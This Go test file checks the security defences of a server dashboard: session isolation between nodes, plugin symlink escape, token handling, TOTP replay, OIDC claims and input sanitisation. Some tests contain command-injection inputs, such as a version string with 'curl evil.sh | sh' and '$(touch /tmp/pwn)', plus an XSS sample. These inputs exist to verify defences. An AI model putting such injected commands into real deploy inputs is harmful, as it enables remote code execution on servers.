package server

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"qy-dash/internal/config"
	"qy-dash/internal/model"
	"qy-dash/internal/plugin/installer"
	"qy-dash/internal/singbox"
	"qy-dash/internal/store"
	"qy-dash/internal/xray"
)

func TestAgentHubCrossNodeSessionIsolationAndRandomID(t *testing.T) {
	hub := NewAgentHub()

	sid1 := hub.allocateSessionID()
	sid2 := hub.allocateSessionID()
	if sid1 == 0 || sid2 == 0 || sid1 == sid2 {
		t.Fatalf("expected distinct non-zero random session IDs, got %d, %d", sid1, sid2)
	}

	// Register terminal session & exec waiter belonging to node-A
	hub.termMu.Lock()
	hub.termSessions[sid1] = &TerminalSession{SessionID: sid1, ClientID: "node-A"}
	hub.termMu.Unlock()

	if got := hub.GetTerminalSessionForClient("node-B", sid1); got != nil {
		t.Fatalf("node-B must NOT access node-A terminal session")
	}
	if got := hub.GetTerminalSessionForClient("node-A", sid1); got == nil {
		t.Fatalf("node-A should access its own terminal session")
	}

	ch := make(chan *ExecResult, 1)
	hub.execMu.Lock()
	hub.execWaiters[sid2] = &execWaiter{clientID: "node-A", ch: ch}
	hub.execMu.Unlock()

	// node-B attempting to spoof exec output/result for node-A must be ignored
	hub.DispatchExecOutputForClient("node-B", sid2, []byte("spoofed\n"))
	hub.DispatchExecResultForClient("node-B", sid2, 0, "spoofed")
	select {
	case res := <-ch:
		t.Fatalf("node-B spoofed result reached node-A waiter: %+v", res)
	default:
	}

	// node-A delivering its own result succeeds
	hub.DispatchExecResultForClient("node-A", sid2, 0, "authentic")
	res := <-ch
	if res.Output != "authentic" {
		t.Fatalf("expected authentic output, got %q", res.Output)
	}

	// Remote fetch waiter isolation
	fch := make(chan *model.RemoteFetchResp, 1)
	hub.fetchMu.Lock()
	hub.fetchWaiters[999] = &fetchWaiter{clientID: "node-A", ch: fch}
	hub.fetchMu.Unlock()

	hub.DispatchFetchResultForClient("node-B", 999, []byte(`{"body":"evil"}`))
	select {
	case resp := <-fch:
		t.Fatalf("node-B spoofed fetch result reached node-A waiter: %+v", resp)
	default:
	}
}

func TestPluginAssetsSymlinkEscapeAndCSP(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	db, err := store.InitDB(filepath.Join(t.TempDir(), "plugin.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	srv.pluginRepo = store.NewPluginRepository(db)

	baseDir := t.TempDir()
	pluginRoot := filepath.Join(baseDir, "demo-plug")
	uiDir := filepath.Join(pluginRoot, "ui")
	outsideDir := filepath.Join(baseDir, "outside")
	_ = os.MkdirAll(uiDir, 0755)
	_ = os.MkdirAll(outsideDir, 0755)

	secretFile := filepath.Join(outsideDir, "leak.html")
	_ = os.WriteFile(secretFile, []byte("<script>alert(1)</script>"), 0644)
	_ = os.Symlink(secretFile, filepath.Join(uiDir, "escape.html"))
	_ = os.WriteFile(filepath.Join(uiDir, "safe.html"), []byte("<h1>hello</h1>"), 0644)

	srv.pluginInstaller = &installer.PluginInstaller{}
	_ = srv.pluginRepo.Create(&model.Plugin{
		ID:            "demo-plug",
		Name:          "Demo",
		Version:       "1.0.0",
		Status:        model.PluginStatusEnabled,
		InstallType:   model.PluginInstallTypeSymlink,
		InstallSource: pluginRoot,
	})

	// 1. Symlink pointing outside rootDir must return 404
	reqEscape := httptest.NewRequest(http.MethodGet, "/api/v1/plugins/demo-plug/ui/escape.html", nil)
	recEscape := httptest.NewRecorder()
	srv.Router().ServeHTTP(recEscape, reqEscape)
	if recEscape.Code != http.StatusNotFound {
		t.Fatalf("expected 404 for escaped symlink asset, got %d", recEscape.Code)
	}

	// 2. Legitimate HTML asset must carry CSP sandbox & nosniff
	reqSafe := httptest.NewRequest(http.MethodGet, "/api/v1/plugins/demo-plug/ui/safe.html", nil)
	recSafe := httptest.NewRecorder()
	srv.Router().ServeHTTP(recSafe, reqSafe)
	if recSafe.Code != http.StatusOK {
		t.Fatalf("expected 200 for safe.html, got %d", recSafe.Code)
	}
	if csp := recSafe.Header().Get("Content-Security-Policy"); csp != "sandbox" {
		t.Fatalf("expected Content-Security-Policy: sandbox, got %q", csp)
	}
	if nosniff := recSafe.Header().Get("X-Content-Type-Options"); nosniff != "nosniff" {
		t.Fatalf("expected X-Content-Type-Options: nosniff, got %q", nosniff)
	}
}

func TestQueryTokenRejectedOnRegularAPIsAndRevocationPersistsAcrossRestart(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	w := loginReq(t, srv, "admin", "admin123", "198.51.100.10")
	if w.Code != http.StatusOK {
		t.Fatalf("login failed: %d", w.Code)
	}
	var loginResp struct {
		Token string `json:"token"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &loginResp)

	// 1. Query ?token= must be rejected on regular HTTP API routes
	reqQuery := httptest.NewRequest(http.MethodGet, "/api/v1/overview?token="+loginResp.Token, nil)
	recQuery := httptest.NewRecorder()
	srv.Router().ServeHTTP(recQuery, reqQuery)
	if recQuery.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401 when passing ?token= on regular HTTP endpoint, got %d", recQuery.Code)
	}

	// 2. Query ?token= must still be accepted for WebSocket paths (/ws/*)
	reqWS := httptest.NewRequest(http.MethodGet, "/ws/metrics?token="+loginResp.Token, nil)
	if tok := srv.extractToken(reqWS); tok != loginResp.Token {
		t.Fatalf("expected extractToken to accept ?token= on /ws/*, got %q", tok)
	}

	// 3. Logout revocation must persist across Server restart using the same SQLite DB
	reqLogout := httptest.NewRequest(http.MethodPost, "/api/v1/auth/logout", nil)
	reqLogout.Header.Set("Authorization", "Bearer "+loginResp.Token)
	recLogout := httptest.NewRecorder()
	srv.Router().ServeHTTP(recLogout, reqLogout)
	if recLogout.Code != http.StatusOK {
		t.Fatalf("logout failed: %d", recLogout.Code)
	}

	srvRestarted := setupTestServerOnSameDB(t, srv)
	if _, valid := srvRestarted.ValidateAuthToken(loginResp.Token); valid {
		t.Fatalf("revoked token remained valid after server restart")
	}
}

func TestTOTPReplayRejectedWithinSameWindow(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	secret, err := generateTOTPSecret()
	if err != nil {
		t.Fatal(err)
	}
	if err := srv.settingsRepo.SaveTOTPConfig(&model.TOTPConfig{
		Enabled: true,
		Secret:  secret,
	}, srv.crypto); err != nil {
		t.Fatal(err)
	}

	nowStep := time.Now().Unix() / totpPeriodSeconds
	code, err := computeTOTPCode(secret, nowStep)
	if err != nil {
		t.Fatal(err)
	}

	if !srv.verifyTOTPOrRecovery(code) {
		t.Fatalf("first use of valid TOTP code should succeed")
	}
	if srv.verifyTOTPOrRecovery(code) {
		t.Fatalf("replay of same TOTP code within 30s step must be rejected")
	}
}

func TestOIDCIDTokenClaimValidation(t *testing.T) {
	cfg := &model.OIDCConfig{
		IssuerURL: "https://idp.example.com/",
		ClientID:  "qy-dash-client",
	}
	now := time.Unix(1700000000, 0)

	if err := validateIDTokenClaims(map[string]any{
		"iss": "https://idp.example.com",
		"aud": "qy-dash-client",
		"exp": float64(now.Unix() + 300),
	}, cfg, now); err != nil {
		t.Fatalf("expected valid claims to pass, got: %v", err)
	}

	if err := validateIDTokenClaims(map[string]any{
		"iss": "https://idp.example.com",
		"aud": "qy-dash-client",
		"exp": float64(now.Unix() - 120),
	}, cfg, now); err == nil {
		t.Fatalf("expected expired id_token to fail")
	}

	if err := validateIDTokenClaims(map[string]any{
		"iss": "https://evil-idp.example.com",
		"aud": "qy-dash-client",
		"exp": float64(now.Unix() + 300),
	}, cfg, now); err == nil {
		t.Fatalf("expected mismatched iss to fail")
	}

	if err := validateIDTokenClaims(map[string]any{
		"iss": "https://idp.example.com",
		"aud": []any{"other-client"},
		"exp": float64(now.Unix() + 300),
	}, cfg, now); err == nil {
		t.Fatalf("expected mismatched aud to fail")
	}
}

func TestShellArgsAndDeployerVersionSanitization(t *testing.T) {
	setCmd, err := buildSafeShellSetArgs(`--env "prod mode" arg2;whoami $(id)`)
	if err != nil {
		t.Fatalf("buildSafeShellSetArgs failed: %v", err)
	}
	if !strings.Contains(setCmd, `'arg2;whoami'`) || !strings.Contains(setCmd, `'$(id)'`) || !strings.Contains(setCmd, `'prod mode'`) {
		t.Fatalf("unexpected quoted set command: %s", setCmd)
	}
	if _, err := buildSafeShellSetArgs(`--broken "unclosed`); err == nil {
		t.Fatalf("expected unclosed quote to fail")
	}

	cryptoSvc, err := config.NewCryptoService("test-secret", t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if _, err := singbox.NewDeployOrchestrator().Deploy(context.Background(), singbox.DeployOptions{
		Server:         &model.Server{Host: "1.2.3.4"},
		CryptoService:  cryptoSvc,
		RealityEnabled: true,
		RealityPort:    443,
		Version:        "1.10.0; curl evil.sh | sh",
		Runner:         func(string) (string, error) { return "", nil },
	}); err == nil {
		t.Fatalf("expected singbox deployer to reject malicious Version")
	}

	if _, err := xray.NewDeployOrchestrator().Deploy(context.Background(), xray.DeployOptions{
		Server:        &model.Server{Host: "1.2.3.4"},
		CryptoService: cryptoSvc,
		Port:          443,
		XrayVersion:   "v1.8.24$(touch /tmp/pwn)",
	}); err == nil {
		t.Fatalf("expected xray deployer to reject malicious XrayVersion")
	}
}

func TestTerminalShareWSRejectsBeforeUpgradeAndSecurityHeadersPresent(t *testing.T) {
	srv, cleanup := setupTestServer(t)
	defer cleanup()

	req := httptest.NewRequest(http.MethodGet, "/ws/terminal/share/nonexistent-token", nil)
	req.RemoteAddr = "198.51.100.55:4444"
	rec := httptest.NewRecorder()
	srv.Router().ServeHTTP(rec, req)

	if rec.Code != http.StatusUnauthorized {
		t.Fatalf("expected HTTP 401 before WebSocket upgrade for invalid token, got %d", rec.Code)
	}
	if rec.Header().Get("X-Content-Type-Options") != "nosniff" {
		t.Fatalf("expected X-Content-Type-Options: nosniff header")
	}
	if rec.Header().Get("Referrer-Policy") != "no-referrer" {
		t.Fatalf("expected Referrer-Policy: no-referrer header")
	}
	if rec.Header().Get("X-Frame-Options") != "SAMEORIGIN" {
		t.Fatalf("expected X-Frame-Options: SAMEORIGIN header")
	}
}
